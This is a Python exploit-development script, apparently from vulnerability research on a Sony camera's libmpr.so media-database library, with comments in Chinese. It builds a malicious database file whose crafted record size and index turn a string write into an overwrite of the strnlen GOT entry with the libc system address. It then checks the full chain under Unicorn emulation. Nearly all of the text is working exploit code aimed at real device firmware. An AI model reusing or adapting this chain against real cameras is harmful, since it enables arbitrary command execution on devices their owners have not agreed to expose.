#!/usr/bin/env python3
"""武器化端到端：Select(真) → ConvRecordInfo2RecordStructure(真) →
   sub_1f2a78(0x1d8) 写 strnlen@got → sub_1f2a78(0xd1) 跳 system 哨兵。
   harness 内 libmpr 基址=0 ⇒ 写目标 = 真 GOT 槽 0x42d4b0-1。
   system 哨兵页映射在 0x7ff7652598（真 libc 值）。"""
import sys, struct
sys.path.insert(0, '.')
import harness as H
import gen_db
from unicorn import *
from unicorn import UcError
from unicorn.arm64_const import *

LIB = "/home/choco/Downloads/20261009sony7c2/final/a7m5-qemu/runtime/original-usr/lib/libmpr.so"
SEL, CONVW = 0x1ef6f0, 0x20f900     # Select / ConvRecordInfo2RecordStructure(写侧)
SYSTEM_ADDR = 0x7ff7652598          # 真机 libc+0x40598（variant A）

MAIN = b"/PRIVATE/M4ROOT/CLIP/C0062.MP4"
WRITE_STR = b"/\x98\x25\x65\xf7\x7f"

# ---- 写偏移：harness 里 libmpr=0, POOL=0x100000000(低32位=0) ----
# dst = POOL+0x10000+(u32)(idx*R)+10 = 0x42d4b0-1 ⇒ (idx*R) mod 2^32 = 0x42d4af-0x1000a
T = (0x42d4b0 - 1 - 0x10000 - 10) & 0xFFFFFFFF
# 约束：R≤0x326666(记录在池内,奇) 且 IDX_W≤122880(FindNextIndex 词界内, ≥64)
_R = None
for _r in range(0xa1, 0x326667, 2):
    _i = (T * pow(_r,-1,1<<32)) & 0xFFFFFFFF
    if 64 <= _i <= 122880 and (_i>>6) >= 1:
        _R, _I = _r, _i; break
R, IDX_W = _R, _I
COUNT = ((IDX_W >> 6) + 1) * 64      # 保证 count>>6 > IDX_W>>6 且 count > IDX_W
HINT = IDX_W
assert (IDX_W * R) & 0xFFFFFFFF == T, hex((IDX_W*R)&0xFFFFFFFF)

def build_db():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)
    used = {0,1,2,3}
    for i in used:
        img[0x4000 + (i>>3)] |= 1 << (i&7)
    # 保证 FindNextIndex 从 hint 扫到的第一个空闲位 = IDX_W：
    # hint=IDX_W → 起始词 = IDX_W>>6, 位 = IDX_W&0x3f —— 该词(idx>>6 词)必须 0（未在 0x4000 区写过）
    def put_rec(idx, rtype, data):
        off = 0x10000 + idx*R
        img[off] = rtype & 0xf
        img[off+4:off+8] = (0x0408ffff).to_bytes(4,'little') if rtype==2 else (0xffffffff).to_bytes(4,'little')
        ln = len(data)
        img[off+8:off+10] = ((ln<<1)|1).to_bytes(2,'little')
        img[off+10:off+10+ln] = data
        ck = gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC
        img[off+0x9e:off+0xa0] = ck.to_bytes(2,'little')
    put_rec(0, 1, b'')
    put_rec(2, 1, MAIN)
    put_rec(3, 1, WRITE_STR)
    # 电影记录 idx=1
    off = 0x10000 + R
    rec = bytearray(0xa0)
    rec[0] = 2
    rec[4:8] = (0x0408ffff).to_bytes(4,'little')  # [7]=04 movie, [6]=08 → 0x722
    rec[8:10] = ((0x51)<<1|1).to_bytes(2,'little')
    struct.pack_into('<H', rec, 0x50, 2)   # 0xd1 → string 2
    struct.pack_into('<H', rec, 0x52, 3)   # 0x1d8 → string 3
    # rec[0x5c]=0：索引第17位全0
    img[off:off+0xa0] = rec
    ck = gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC
    img[off+0x9e:off+0xa0] = ck.to_bytes(2,'little')
    for i in range(15):
        v = gen_db.calc_checksum(img, 0x4000+i*0x400, 0x400) % gen_db.MOD_HDR
        struct.pack_into('<I', img, 0x7c00+4*i, v)
    for cko, start, length in ((0x3FFC,0,0x3FFC),(0x7FFC,0x7C40,0x3BC),(0xBFFC,0x8000,0x3FFC),(0xFFFC,0xC000,0x3FFC)):
        v = gen_db.calc_checksum(img, start, length) % gen_db.MOD_HDR
        struct.pack_into('<I', img, cko, v)
    return bytes(img)

img = build_db()
open('weapon_test.bin','wb').write(img)

uc = Uc(UC_ARCH_ARM64, UC_MODE_ARM)
H.load_elf(uc, LIB)
und, n = H.apply_elf_relocs(uc, LIB)
stubs = H.Stubs()
heap_ptr = H.setup_common(uc, stubs, img, card_image=False)
impl = {"strnlen": stubs.get("strnlen"), "strncpy": stubs.get("strncpy"),
    "memset": stubs.get("memset"), "memcmp": stubs.get("memcmp"),
    "__strncpy_chk": stubs.get("strncpy_chk"), "__stack_chk_fail": stubs.get("brk"),
    "malloc": stubs.get("malloc", heap=heap_ptr), "_Znwm": stubs.get("malloc", heap=heap_ptr),
    "_Znam": stubs.get("malloc", heap=heap_ptr), "realloc": stubs.get("ret0"), "free": stubs.get("ret0"),
    "pthread_mutex_lock": stubs.get("ret0"), "pthread_mutex_unlock": stubs.get("ret0"),
    "pthread_rwlock_rdlock": stubs.get("ret0"), "pthread_rwlock_unlock": stubs.get("ret0")}
strnlen_slot = None
for slot,name in und.items():
    if name in impl:
        uc.mem_write(slot, impl[name].to_bytes(8,"little"))
        if name == "strnlen": strnlen_slot = slot
uc.mem_write(0x1e8a70, stubs.code("ret"))
for a in (0x1F0250, 0x1F18C4):   # SetFlushArea* -> ret（e2e 同款）
    uc.mem_write(a, stubs.code("ret"))
# memcpy python-hook 桩
MC_TRAMP = H.TRAMP + 0x20000
uc.mem_map(MC_TRAMP, 0x1000, UC_PROT_ALL) if not True else None
def _memcpy_hook(uc, addr, size, ud):
    from unicorn.arm64_const import UC_ARM64_REG_X0 as _X0, UC_ARM64_REG_X1 as _X1, UC_ARM64_REG_X2 as _X2, UC_ARM64_REG_PC as _PC, UC_ARM64_REG_LR as _LR
    dst=uc.reg_read(_X0); s=uc.reg_read(_X1); n=uc.reg_read(_X2)
    if 0 < n < (1<<24):
        uc.mem_write(dst, bytes(uc.mem_read(s, n)))
    uc.reg_write(_PC, uc.reg_read(_LR))
uc.hook_add(UC_HOOK_CODE, _memcpy_hook, begin=MC_TRAMP, end=MC_TRAMP+4)
for slot,name in list(und.items()):
    if name == "memcpy":
        uc.mem_write(slot, MC_TRAMP.to_bytes(8,"little"))
stubs.flush(uc)
uc.mem_write(0x4e77a8+4, (3).to_bytes(4,'little'))
uc.mem_write(0x4e77bc + 1*0x80, b"A")

# system 哨兵：映射 0x7ff7652000 页，0x7ff7652598 放 brk-变体：记录 x0 后返回 0
SYS_PAGE = SYSTEM_ADDR & ~0xFFF
uc.mem_map(SYS_PAGE, 0x1000, UC_PROT_ALL)
sys_hit = []
def sys_hook(uc, addr, size, ud):
    sys_hit.append((uc.reg_read(UC_ARM64_REG_X0), uc.reg_read(UC_ARM64_REG_X1)))
uc.mem_write(SYSTEM_ADDR, stubs.code("ret0"))
stubs.flush(uc)
import ctypes
uc.hook_add(UC_HOOK_CODE, sys_hook, begin=SYSTEM_ADDR, end=SYSTEM_ADDR+4)

# 记录 GOT 槽初值（真 strnlen 桩）
got_before = int.from_bytes(bytes(uc.mem_read(0x42d4b0,8)),'little')
print(f"strnlen GOT slot 0x42d4b0 before: {got_before:#x}")
print(f"T={T:#x} R={R} IDX_W={IDX_W} COUNT={COUNT} HINT={HINT}")

RI = H.HEAP + 0x100000
TIME = H.HEAP + 0x200000   # DefStruct::LocalTime
uc.mem_write(RI, b'\x00'*0xc00)

def call(addr, x0,x1,x2,x3, tag):
    uc.reg_write(UC_ARM64_REG_SP, H.STACK + 0x80000)
    uc.reg_write(UC_ARM64_REG_X29, 0)
    uc.reg_write(UC_ARM64_REG_LR, H.SENTINEL)
    uc.reg_write(UC_ARM64_REG_X0, x0); uc.reg_write(UC_ARM64_REG_X1, x1)
    uc.reg_write(UC_ARM64_REG_X2, x2); uc.reg_write(UC_ARM64_REG_X3, x3)
    try:
        uc.emu_start(addr, H.SENTINEL, count=20_000_000)
        r = uc.reg_read(UC_ARM64_REG_X0); print(f"{tag}: rc={r:#x}"); return r
    except UcError as e:
        print(f"{tag}: EXC {e} PC={uc.reg_read(UC_ARM64_REG_PC):#x}"); return None

r1 = call(SEL, 0xffffffff, 0x41000000|1, RI, 0, "Select")
ri = bytes(uc.mem_read(RI, 0xc00))
print("  0xd1 =", ri[0xd1:0xd1+36].split(b'\0')[0])
print("  0x1d8=", ri[0x1d8:0x1d8+12])

if r1 == 0:
    # ConvRecordInfo2RecordStructure(slot=1, &recordInfo, &time, out?) —— 查参数
    # 0x20f900: a0=?(slot), a1=&recordInfo, a2=&LocalTime, a3=out
    trace_tail=[]
def _tr(uc, addr, size, ud):
    trace_tail.append(addr)
    if len(trace_tail)>24: trace_tail.pop(0)
uc.hook_add(UC_HOOK_CODE, _tr)
trace2=[]
def _tr2(uc,a,s,u):
    trace2.append(a)
    if len(trace2)>20: trace2.pop(0)
uc.hook_add(UC_HOOK_CODE, _tr2)
CALLLOG=[]
def _cl(uc, addr, size, ud):
    CALLLOG.append(addr)
for _a,_n in ((0x1f2a78,'sub_1f2a78'),(0x1f2248,'CreateStringRecord'),(0x1e9cd0,'FindNextIndex')):
    uc.hook_add(UC_HOOK_CODE, lambda u,a,s,d,n=_n: CALLLOG.append(n), begin=_a, end=_a+4)
r2 = call(CONVW, 1, RI, TIME, H.HEAP+0x180000, "ConvWrite")
got_after = int.from_bytes(bytes(uc.mem_read(0x42d4b0,8)),'little')
print(f"strnlen GOT slot after: {got_after:#x}  (expect {SYSTEM_ADDR:#x})")
print("system hits:", [(hex(a), hex(b)) for a,b in sys_hit])
print("CALLLOG:", CALLLOG[:40])
print("tail-conv:", [hex(a) for a in trace_tail][-14:])
print("tail-post:", [hex(a) for a in trace2][-14:])
print("tail2:", [hex(a) for a in trace2])
print("tail before exc:", [hex(a) for a in trace_tail])

if sys_hit:
        x0 = sys_hit[-1][0]
        s = bytes(uc.mem_read(x0, 80)).split(b'\0')[0]
        print("system arg:", s)